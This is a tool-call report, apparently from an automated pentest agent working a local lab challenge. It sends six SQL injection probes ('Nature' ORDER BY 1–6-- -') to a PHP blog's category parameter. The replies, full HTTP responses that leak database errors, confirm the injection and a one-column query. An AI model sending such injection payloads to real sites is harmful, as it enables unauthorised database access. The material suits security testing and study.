# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MrK1PzGlwr3h0bKaIa0Lc3kktG
- **Identifier**: order_by_column_count

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 6
method: GET
query:
    category: Nature' ORDER BY {{int(1-6)}}-- -
redirect-times: 3
runtime_id: b4f3e845-f449-4c10-8dce-11a12bdf9a1d
timeout: 15
url: http://127.0.0.1:32949/index.php
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 1402,
      "duration_ms": 11,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php?category=Nature%27+ORDER+BY+1--+-",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /index.php?category=Nature%27+ORDER+BY+1--+- HTTP/1.1\r\nHost: 127.0.0.1:32949\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 213,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 05:30:32 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1402\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eBlog Home\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n\u003cdiv class=\"container\"\u003e\n    \u003ch1\u003eWelcome to Our Blog\u003c/h1\u003e\n\n\n    \u003cform action=\"\" method=\"GET\"\u003e\n        \u003clabel for=\"category\"\u003eChoose a category:\u003c/label\u003e\n        \u003cselect name=\"category\" id=\"category\" onchange=\"this.form.submit()\"\u003e\n            \u003coption value=\"\"\u003eAll Categories\u003c/option\u003e        \n            \u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Nature' \u003eNature\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Tech' \u003eTech\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Cooking' \u003eCooking\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Photography' \u003ePhotography\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Health' \u003eHealth\u003c/option\u003e        \u003c/select\u003e\n    \u003c/form\u003e\n\n    \u003cp\u003eNo posts found.\u003c/p\u003e\u003c/div\u003e\n\u003ca href=\"admin.php\"\u003eAdmin Login\u003c/a\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/temp/http-response-1990988487.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 05:30:32 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1402\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eBlog Home\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n\u003cdiv class=\"container\"\u003e\n    \u003ch1\u003eWelcome to Our Blog\u003c/h1\u003e\n\n\n    \u003cform action=\"\" method=\"GET\"\u003e\n        \u003clabel for=\"category\"\u003eChoose a category:\u003c/label\u003e\n        \u003cselect name=\"category\" id=\"category\" onchange=\"this.form.submit()\"\u003e\n            \u003coption value=\"\"\u003eAll Categories\u003c/option\u003e        \n            \u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Nature' \u003eNature\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Tech' \u003eTech\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Cooking' \u003eCooking\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Photography' \u003ePhotography\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Health' \u003eHealth\u003c/option\u003e        \u003c/select\u003e\n    \u003c/form\u003e\n\n    \u003cp\u003eNo posts found.\u003c/p\u003e\u003c/div\u003e\n\u003ca href=\"admin.php\"\u003eAdmin Login\u003c/a\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1601,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32949/index.php?category=Nature%27+ORDER+BY+1--+-"
    },
    {
      "artifact_error": null,
      "body_size": 1373,
      "duration_ms": 7,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php?category=Nature%27+ORDER+BY+2--+-",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /index.php?category=Nature%27+ORDER+BY+2--+- HTTP/1.1\r\nHost: 127.0.0.1:32949\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 213,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 05:30:32 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1373\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eBlog Home\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n\u003cdiv class=\"container\"\u003e\n    \u003ch1\u003eWelcome to Our Blog\u003c/h1\u003e\n\n\n    \u003cform action=\"\" method=\"GET\"\u003e\n        \u003clabel for=\"category\"\u003eChoose a category:\u003c/label\u003e\n        \u003cselect name=\"category\" id=\"category\" onchange=\"this.form.submit()\"\u003e\n            \u003coption value=\"\"\u003eAll Categories\u003c/option\u003e        \n            \u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Nature' \u003eNature\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Tech' \u003eTech\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Cooking' \u003eCooking\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Photography' \u003ePhotography\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Health' \u003eHealth\u003c/option\u003e        \u003c/select\u003e\n    \u003c/form\u003e\n\n    Error in query: Unknown column '2' in 'order clause'",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/temp/http-response-3383142767.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 05:30:32 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1373\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eBlog Home\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n\u003cdiv class=\"container\"\u003e\n    \u003ch1\u003eWelcome to Our Blog\u003c/h1\u003e\n\n\n    \u003cform action=\"\" method=\"GET\"\u003e\n        \u003clabel for=\"category\"\u003eChoose a category:\u003c/label\u003e\n        \u003cselect name=\"category\" id=\"category\" onchange=\"this.form.submit()\"\u003e\n            \u003coption value=\"\"\u003eAll Categories\u003c/option\u003e        \n            \u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Nature' \u003eNature\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Tech' \u003eTech\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Cooking' \u003eCooking\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Photography' \u003ePhotography\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Health' \u003eHealth\u003c/option\u003e        \u003c/select\u003e\n    \u003c/form\u003e\n\n    Error in query: Unknown column '2' in 'order clause'",
      "response_received": true,
      "response_size": 1572,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32949/index.php?category=Nature%27+ORDER+BY+2--+-"
    },
    {
      "artifact_error": null,
      "body_size": 1373,
      "duration_ms": 7,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php?category=Nature%27+ORDER+BY+3--+-",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /index.php?category=Nature%27+ORDER+BY+3--+- HTTP/1.1\r\nHost: 127.0.0.1:32949\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 213,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 05:30:32 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1373\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eBlog Home\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n\u003cdiv class=\"container\"\u003e\n    \u003ch1\u003eWelcome to Our Blog\u003c/h1\u003e\n\n\n    \u003cform action=\"\" method=\"GET\"\u003e\n        \u003clabel for=\"category\"\u003eChoose a category:\u003c/label\u003e\n        \u003cselect name=\"category\" id=\"category\" onchange=\"this.form.submit()\"\u003e\n            \u003coption value=\"\"\u003eAll Categories\u003c/option\u003e        \n            \u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Nature' \u003eNature\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Tech' \u003eTech\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Cooking' \u003eCooking\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Photography' \u003ePhotography\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Health' \u003eHealth\u003c/option\u003e        \u003c/select\u003e\n    \u003c/form\u003e\n\n    Error in query: Unknown column '3' in 'order clause'",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/temp/http-response-3598149420.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 05:30:32 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1373\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eBlog Home\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n\u003cdiv class=\"container\"\u003e\n    \u003ch1\u003eWelcome to Our Blog\u003c/h1\u003e\n\n\n    \u003cform action=\"\" method=\"GET\"\u003e\n        \u003clabel for=\"category\"\u003eChoose

... [truncated 7177 tokens, 51992 bytes and 584 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

003e        \n            \u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Nature' \u003eNature\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Tech' \u003eTech\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Cooking' \u003eCooking\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Photography' \u003ePhotography\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Health' \u003eHealth\u003c/option\u003e        \u003c/select\u003e\n    \u003c/form\u003e\n\n    Error in query: Unknown column '6' in 'order clause'",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/temp/http-response-3295826537.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 05:30:32 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1373\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eBlog Home\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" href=\"styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n\u003cdiv class=\"container\"\u003e\n    \u003ch1\u003eWelcome to Our Blog\u003c/h1\u003e\n\n\n    \u003cform action=\"\" method=\"GET\"\u003e\n        \u003clabel for=\"category\"\u003eChoose a category:\u003c/label\u003e\n        \u003cselect name=\"category\" id=\"category\" onchange=\"this.form.submit()\"\u003e\n            \u003coption value=\"\"\u003eAll Categories\u003c/option\u003e        \n            \u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Nature' \u003eNature\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Tech' \u003eTech\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Cooking' \u003eCooking\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Photography' \u003ePhotography\u003c/option\u003e\u003cbr /\u003e\n\u003cb\u003eNotice\u003c/b\u003e:  Undefined variable: category in \u003cb\u003e/var/www/html/index.php\u003c/b\u003e on line \u003cb\u003e28\u003c/b\u003e\u003cbr /\u003e\n\u003coption value='Health' \u003eHealth\u003c/option\u003e        \u003c/select\u003e\n    \u003c/form\u003e\n\n    Error in query: Unknown column '6' in 'order clause'",
      "response_received": true,
      "response_size": 1572,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32949/index.php?category=Nature%27+ORDER+BY+6--+-"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/temp/http-results-3298222571.txt",
  "request_completed_count": 6,
  "request_count": 6,
  "request_sent_count": 6,
  "response_received_count": 6,
  "status_code_distribution": {
    "200": 6
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 6 requests, concurrent=1 ===
[info] [1/6] http://127.0.0.1:32949/index.php?category=Nature%27+ORDER+BY+1--+- -> status=200, body=1402 bytes, duration=11ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/6] http://127.0.0.1:32949/index.php?category=Nature%27+ORDER+BY+2--+- -> status=200, body=1373 bytes, duration=7ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/6] http://127.0.0.1:32949/index.php?category=Nature%27+ORDER+BY+3--+- -> status=200, body=1373 bytes, duration=7ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/6] http://127.0.0.1:32949/index.php?category=Nature%27+ORDER+BY+4--+- -> status=200, body=1373 bytes, duration=9ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/6] http://127.0.0.1:32949/index.php?category=Nature%27+ORDER+BY+5--+- -> status=200, body=1373 bytes, duration=9ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/6] http://127.0.0.1:32949/index.php?category=Nature%27+ORDER+BY+6--+- -> status=200, body=1373 bytes, duration=10ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/temp/http-results-3298222571.txt
[info] === Batch Request Summary ===
Total: 6, Sent: 6, Responses: 6, Filtered: 0, Transport errors: 0
Status distribution: map[200:6]

--- Request #1 ---
URL: http://127.0.0.1:32949/index.php?category=Nature%27+ORDER+BY+1--+-
Path: /index.php?category=Nature%27+ORDER+BY+1--+-
HTTPS: false
Status: 200
Size: 1402 bytes
Duration: 11ms
request #1 packet (preview):
GET /index.php?category=Nature%27+ORDER+BY+1--+- HTTP/1.1
Host: 127.0.0.1:32949
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/temp/http-response-1990988487.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 05:30:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1402


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option>        </select>
    </form>

    <p>No posts found.</p></div>
<a href="admin.php">Admin Login</a>
</body>
</html>


--- Request #2 ---
URL: http://127.0.0.1:32949/index.php?category=Nature%27+ORDER+BY+2--+-
Path: /index.php?category=Nature%27+ORDER+BY+2--+-
HTTPS: false
Status: 200
Size: 1373 bytes
Duration: 7ms
request #2 packet (preview):
GET /index.php?category=Nature%27+ORDER+BY+2--+- HTTP/1.1
Host: 127.0.0.1:32949
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/temp/http-response-3383142767.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 05:30:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1373


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option>        </select>
    </form>

    Error in query: Unknown column '2' in 'order clause'

--- Request #3 ---
URL: http://127.0.0.1:32949/index.php?category=Nature%27+ORDER+BY+3--+-
Path: /index.php?category=Nature%27+ORDER+BY+3--+-
HTTPS: false
Status: 200
Size: 1373 bytes
Duration: 7ms
request #3 packet (preview):
GET /index.php?category=Nature%27+ORDER+BY+3--+- HTTP/1.1
Host: 127.0.0.1:32949
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/temp/http-response-3598149420.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 05:30:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1373


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
